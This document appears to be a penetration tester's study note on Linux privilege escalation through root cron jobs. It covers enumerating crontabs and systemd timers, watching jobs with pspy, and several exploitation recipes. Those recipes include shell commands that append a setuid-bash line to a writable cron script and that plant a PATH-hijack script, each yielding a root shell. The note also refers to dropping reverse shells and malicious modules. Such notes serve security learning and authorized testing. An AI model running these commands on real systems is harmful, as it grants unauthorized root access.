---
tags: [privesc-linux]
---
# Cron Jobs & Scheduled Tasks

> Root runs scripts on a schedule. If you can influence *what* runs, you get code execution as root.
> Related: [[Linux PrivEsc MOC]] · [[PATH and Wildcard Injection]] · [[Linux Enumeration]]

## Where cron lives
```bash
cat /etc/crontab                 # system crontab (shows the USER each job runs as)
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/
crontab -l                       # current user's crontab
ls -la /var/spool/cron/crontabs/ 2>/dev/null
cat /etc/cron.allow /etc/cron.deny 2>/dev/null
grep -r "CRON" /var/log/syslog 2>/dev/null      # evidence of jobs firing
```
Also **systemd timers**: `systemctl list-timers --all`.

## The catch: find hidden jobs with pspy
Many root cron jobs are **not** in a crontab you can read (they're the root user's own crontab). `pspy` shows
processes/cron firing in real time, no root needed:
```bash
./pspy64        # watch for a script running as UID 0 every minute/5min
```
This is *the* tool for cron privesc — leave it running while you enumerate. → [[Linux Enumeration]]

## Exploitation cases (root runs a job → you influence it)

### 1. Writable script
The cron runs a script you can **write to**:
```bash
ls -la /path/to/cronscript.sh          # is it writable by you / your group?
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /path/to/cronscript.sh
# wait for the job, then:
/tmp/rootbash -p                        # → root
```
Or drop a reverse shell line. → [[Reverse and Bind Shells]]

### 2. Writable directory / file the script consumes
The script isn't writable but it *processes files* in a writable dir (`for f in /opt/incoming/*`), or `source`s
a config you can write, or `tar`s a wildcard → **wildcard injection**. → [[PATH and Wildcard Injection]]

### 3. Relative-path / PATH hijack
The cron script calls a command without a full path (`backup` instead of `/usr/bin/backup`), and `PATH` in the
crontab starts with a dir you can write:
```bash
echo -e '#!/bin/bash\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > /writable/backup
chmod +x /writable/backup       # cron runs YOUR backup as root
```
→ [[PATH and Wildcard Injection]]

### 4. Writable library / module the script imports
A root Python/Bash script imports a module from a writable dir → drop a malicious module of that name.

## Confirming the schedule
Note the timing fields so you know when to expect execution (`* * * * *` = every minute). Don't assume it
failed — wait a full cycle. Use `pspy` to *see* it fire.

## Pitfalls  #rabbit-hole
- Only checking `crontab -l` (your own) and missing root's jobs → run **pspy**.
- Editing the script but the job runs as a *different* user than root — check the user column in `/etc/crontab`.
- Not waiting long enough for the schedule; or the job needs specific input files present.
- The script is not writable but its **directory** is → you can sometimes replace/rename it.
